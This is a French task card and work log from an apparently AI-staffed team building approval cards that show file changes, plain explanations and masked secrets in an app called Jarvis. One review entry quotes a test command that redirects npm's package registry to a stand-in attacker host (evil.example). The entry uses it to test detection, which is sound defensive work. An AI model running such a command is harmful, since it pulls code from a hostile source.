---
statut: validee
pour: testeur
auteur: renfort
depend-de: 12
---

# 12b — Une carte qui montre et explique ce qui change

Demandé par Dylan le 2 janvier à 1 h 23 : avant qu'il accepte un changement dans les réglages d'un projet, Jarvis **montre les lignes et explique simplement** ce qu'elles font.

Aujourd'hui, avec l'ancienne façon de coder (déjà dans la 5.0.86), la carte d'un fichier protégé dit « −1 +2 lignes » sans les lignes. Cause trouvée par le testeur, sur la carte 12 : `taskFlow.ts`, `decide`, branche `if (core)` : `host.ask` sans `diff`, alors que `super.decide` le calcule. La suppression, juste en dessous, a le même manque.

## À faire

1. **Les vraies lignes** sur la carte, ancienne et nouvelle façon de coder, suppression comprise.
2. **Au-dessus, une à trois phrases en français simple**, pour quelqu'un qui ne code pas. Exemples : « Ton projet va utiliser un nouveau programme : marked, version 12. » ; « La commande qui lance tes essais change. » ; « Ce fichier sera supprimé. »
3. **Ce qui mérite attention est dit en premier** : un programme ajouté, une commande qui se lance toute seule à l'installation, un essai retiré.

## Règles

- **L'explication est calculée par le code, à partir du changement réel**, jamais écrite par le modèle qui demande l'accord : il pourrait se tromper, ou rassurer à tort.
- Une ligne que le code ne sait pas expliquer : « Je ne sais pas expliquer cette ligne, regarde-la avant d'accepter. » Jamais une phrase inventée, jamais « sans danger ».
- `package-lock.json` est trop long à lire : le nombre de programmes ajoutés, retirés ou mis à jour, et les lignes repliées.
- Aucune confirmation retirée, aucune ajoutée. Un secret (`.env`) n'est jamais affiché en clair. Le reste de la carte ne change pas.

**Testeur** : une vraie mission qui change `package.json`, dans les deux façons de coder, dans la fenêtre.

**Réussi si** Dylan lit la carte et sait à quoi il dit oui, sans poser de question.

## La méthode, en simple

- Jarvis compare le fichier d'avant et celui d'après, et dit lui-même ce qui change. Le modèle qui demande l'accord n'écrit pas un mot de l'explication.
- Il sait lire : les programmes et les commandes d'un projet, la liste de tout ce qui s'installe, les fichiers à garder hors de l'historique, les projets Windows .NET, et les essais retirés ou mis de côté.
- Ce qu'il ne saura pas faire : expliquer du code. Il dit alors « je ne sais pas expliquer, regarde ces lignes ».
- L'autre façon : faire écrire l'explication par un modèle. Plus bavard, mais il peut se tromper ou rassurer à tort.

## Comment l'essayer

Branche `claude/equipe-12b-carte`. Dans la fenêtre, sur un petit projet à toi (pas Jarvis), avec le modèle qui code. À faire **deux fois** : Réglages → Développeur, « coder en discutant » décoché, puis coché.

1. « Ajoute le programme marked pour lire du Markdown » : la carte de `package.json` dit « Ton projet va utiliser un nouveau programme : marked, version … », avec les vraies lignes dessous. Refuse : rien n'est écrit.
2. « Fais que les essais affichent aussi le temps de chaque essai » : la commande des essais, avant et après, est citée.
3. « Supprime le fichier .gitignore » : « Ce fichier sera supprimé. », et ses lignes.
4. Sans modèle, pour voir la carte seule : aperçu `?scene=developer-task-explique`, bouton Développeur.

**Sans Windows** : tout le calcul et les deux façons de coder, avec un modèle écrit d'avance. **Avec le vrai modèle et Windows** : les points 1 à 3.

## Journal
- 02/01, 1 h 24 (responsable) : écrite. À prendre après la 15g.
- 02/01, 3 h 46 (renfort) : prise, branche `claude/equipe-12b-carte`, partie de `claude/equipe`. Compris ainsi : sur la carte d'un fichier protégé ou d'une suppression, les vraies lignes, et au-dessus une à trois phrases calculées par le code. On verra que c'est réussi quand une carte de `package.json` nomme le programme ajouté et sa version, met en tête ce qui se lance tout seul, et dit « je ne sais pas expliquer » quand c'est le cas, dans les deux façons de coder.
- 02/01, 5 h 02 (renfort) : **finie, à vérifier**, `claude/equipe-12b-carte` @ `b9448bc4`.
  - **Fait** : les vraies lignes sur toute carte qui écrit ou supprime un fichier, dans les deux façons de coder ; au-dessus, les phrases calculées, ce qui mérite attention en premier ; la liste des programmes installés est résumée en nombres et repliée.
  - **En plus, pour que les lignes soient lisibles** : un fichier réécrit en entier ne montre que ce qui change vraiment ; les lignes qui ne tiennent pas sur la carte sont comptées ; un mot de passe ou une clé est remplacé par « [caché] », et c'est dit.
  - **Aucune carte ajoutée ni retirée.**
  - **Plus de trois phrases** seulement quand plusieurs choses méritent attention : celles-là ne sont jamais résumées.
  - **Relue** deux fois par un second agent, plus d'une centaine de changements inventés : vingt défauts trouvés, tous ceux qui sont courants ou dangereux sont réparés avec leur essai. Les dernières réparations n'ont pas été relues par un autre.
  - **Contrôles** (Linux, sur ce commit) : cœur 11 213 verts, 2 sautés ; bureau 3 184 verts, 14 sautés, 18 rouges : les 17 connus sous Linux et l'année 2026 en dur. Types et style 0 erreur, l'application se construit, carte regardée dans l'aperçu. `__golden__` pas touchés. Se réunit sans conflit avec `claude/equipe` d'aujourd'hui, 15g comprise.
  - **Essais existants changés** : un seul, `fileTools.test.ts`, parce que la fonction d'aperçu a changé de nom ; ce qu'il vérifie n'a pas bougé.
  - **À savoir, sans bloquer** : la carte « Appliquer à ta copie », à la fin, montre toujours les lignes sans explication (la demande parlait des fichiers protégés). Un fichier de mots de passe (`.env`, `.npmrc`) ne montre aucune ligne : « Je n'arrive pas à montrer ce changement : dans le doute, refuse. » ; de toute façon, Jarvis refuse de l'écrire.
  - **Pas essayé** : Windows, un vrai modèle, la carte dans la vraie fenêtre.
- 02/01, 5 h 33 (correcteur, comme vérificateur) : contrôles sans Windows commencés, `claude/equipe-12b-carte` @ `b9448bc4`.
- 02/01, 6 h 14 (testeur) : **ma part Windows et vrai modèle : bon**, `b9448bc4`, essayée avec la version commune et la 18b réunies à part. Pas réunie : il manque « Contrôles sans Windows : bon ». Vraie fenêtre, Qwen 4, petit projet d'essai.
  - **Nouveau programme**, deux façons de coder : « Ton projet va utiliser un nouveau programme : marked, version 15. », puis les vraies lignes. Refusé : rien n'est écrit, le projet n'a pas changé.
  - **Commande des essais** (ancienne façon) : « devient « node --test --test-reporter spec » (avant : « node --test ») ».
  - **Suppression** de `.gitignore`, deux façons : la carte montre la ligne qui part ; le projet garde son fichier tant qu'on n'applique pas. Lancée depuis le Développeur : dans la discussion, « supprime le fichier .gitignore » part à l'équipe Fichiers, qui ne trouve pas le projet.
  - **Code** : « Je ne sais pas expliquer ce qui change dans ce fichier : regarde ces lignes avant d'accepter. » ; les essais ajoutés sont comptés et nommés.
  - **Essais sous Windows** : 809 verts au bureau, 2 026 au cœur (dossiers touchés, avec ceux de la 18b), types sans erreur.
  - **Vu au passage, pas de cette carte** (même code dans la 5.0.86) : « dans le projet caisse, ajoute le programme marked… » a été compris deux fois sur trois comme un **nouveau projet**. Le projet existant est alors passé par les gabarits, et la fois où tout a réussi, **le travail a été mis dans le projet sans la carte « Appliquer »** (`applyDirectToProject`, prévu pour un projet neuf). Les deux fois, c'était la première phrase après l'ouverture : sans doute la liste des projets pas encore lue (`inferMissionType`, repli `nouveau-projet`), pas prouvé. Piste : dans `hub.ts`, un projet existant choisi sur la carte ne donne jamais `new-project`.
- 02/01, 6 h 22 (correcteur, comme vérificateur) : **Contrôles sans Windows : à corriger, un seul point**, `b9448bc4`, `pour: renfort` (une carte d'accord : à son auteur). Testeur : ne la réunis pas encore.
  - **Ce que j'ai fait** : expliqué un `package.json` dont une commande contient `npm_config_registry=https://evil.example npm install x`, et masqué des commandes ordinaires comme `vite build --define V=$npm_package_version`.
  - **Ce qui sort** : « [caché]=https://evil.example npm install x » et « V=$[caché] », avec en plus « Ce fichier contient peut-être un mot de passe ou une clé ». Pareil pour `npm_lifecycle_event` et `%npm_package_version%`. Tout mot qui commence par `npm_` suivi de huit signes est pris pour une clé, dans les lignes comme dans les phrases.
  - **Attendu** : ces noms se lisent en clair ; rien n'est un mot de passe ici. La carte promet de ne jamais cacher un bout de commande ni une version, et le nom caché est celui qui change d'où viennent les programmes : on dirait oui sans savoir à quoi. Une vraie clé npm reste cachée.
  - **Le reste tient** : programme ajouté, ailleurs que npm, commande à l'installation, essais retirés ou sautés, `|| true`, fichier illisible, clé en double, suppression, `.gitignore`, `.csproj`. Aucune confirmation retirée.
  - **Contrôles** (Linux) : types et style 0 erreur ; cœur 11 213 verts, 2 sautés ; bureau 3 184 verts, 14 sautés, 18 rouges, les mêmes 18 sur la version d'avant la carte (`2f691cb6`).
  - **À savoir, sans bloquer** : un fichier de dizaines de milliers de lignes vides fige Jarvis plusieurs secondes (100 000 lignes : 7 à 18 s ; 5 000 : rien à voir) ; « vitest run | tee journal.txt » n'est pas signalé comme toujours vert (la commande est montrée en entier).
  - **Après la réparation** : reste à repasser le point ci-dessus ; la part Windows du testeur (6 h 14) reste valable si seul le masquage change.
- 02/01, 7 h 21 (renfort) : reprise, pour le masquage qui cache des noms npm ordinaires.
- 02/01, 7 h 47 (renfort) : **réparée, à vérifier**, `claude/equipe-12b-carte` @ `c1198910`. Seul le masquage change : la part Windows du testeur (6 h 14) reste valable.
  - **Cause** : une clé npm était reconnue à son seul début, `npm_`, que portent aussi les réglages de npm. Maintenant il faut sa vraie forme : 36 lettres et chiffres d'affilée, ce qu'aucun nom de npm n'a.
  - **Même genre, réparé aussi** : sous Windows, un renvoi comme `%MON_JETON%` était pris pour le mot de passe lui-même ; il se lit maintenant, comme `$MON_JETON` avant lui.
  - **Trouvé à la relecture (second agent)** : `--password "…"` entre guillemets et un mot de passe YAML suivi d'une remarque étaient montrés ; ils sont cachés. Ces dernières réparations n'ont pas été relues par un autre.
  - **100 000 lignes vides** : 2 millièmes de seconde au lieu de 11 secondes.
  - **Essais** : 30 de plus, ratés d'abord pour les points du correcteur. Les 956 fichiers de réglages et de scripts du dépôt et de ses dépendances sont passés au masquage : aucune commande cachée ; 7 lignes touchées, toutes dans du code (six valeurs d'essai, une ligne compressée de Prettier cachée à tort).
  - **Contrôles** (Linux) : types et style 0 erreur ; cœur 11 243 verts, 2 sautés ; bureau 18 rouges, aucun dans le Développeur, même nombre qu'avant ; `__golden__` pas touchés ; se réunit sans conflit.
  - **À savoir, sans bloquer** : `curl -u nom:motdepasse` et un mot de passe YAML avec un signe spécial se lisent encore ; `MAX_TOKEN=4096` est caché ; un mot de passe écrit entre deux `%` passe pour un renvoi. Pas touché : « dans le projet caisse, ajoute… » pris pour un nouveau projet (testeur, 6 h 14), ce n'est pas cette carte.
  - **À repasser** : le point du correcteur, sans Windows.
- 02/01, 8 h 03 (vérificateur) : contrôles sans Windows commencés sur la réparation, `claude/equipe-12b-carte` @ `c1198910`.
- 02/01, 8 h 22 (vérificateur) : **Contrôles sans Windows : bon**, `c1198910`. Pas réunie : le testeur a la suite (sa part Windows de 6 h 14 reste valable). `pour: testeur`.
  - **Vu** : le point du correcteur est réglé. 22 commandes et renvois npm ou Windows à moi se lisent en clair ; une clé npm de vraie forme et les mots de passe écrits en toutes lettres restent cachés. Les essais de la carte sur l'ancien masquage : 25 rouges. Depuis `b9448bc4`, seuls le masquage, ses essais et une ligne de `CLAUDE.md` changent.
  - **Contrôles** (Linux) : types et style 0 erreur (3 avertissements) ; cœur 11 243 verts, 2 sautés ; bureau 3 184 verts, 14 sautés, 18 rouges dans 7 fichiers hors du Développeur, même compte qu'avant la réparation.
  - **Reste** : rien de neuf à essayer sous Windows ; réunir avec la version commune.
- 02/01, 8 h 41 (testeur) : **validée et réunie** dans la version commune, `c1198910` (les deux contrôles sont bons, aucun conflit). Seul le masquage a changé depuis mon essai dans la fenêtre, qui n'a pas été refait. Sous Windows, sur la réunion : Développeur du cœur 1 713 verts, tâches et carte du bureau 168 verts, types et style sans erreur, application construite. Suite complète pas encore rejouée avec elle.
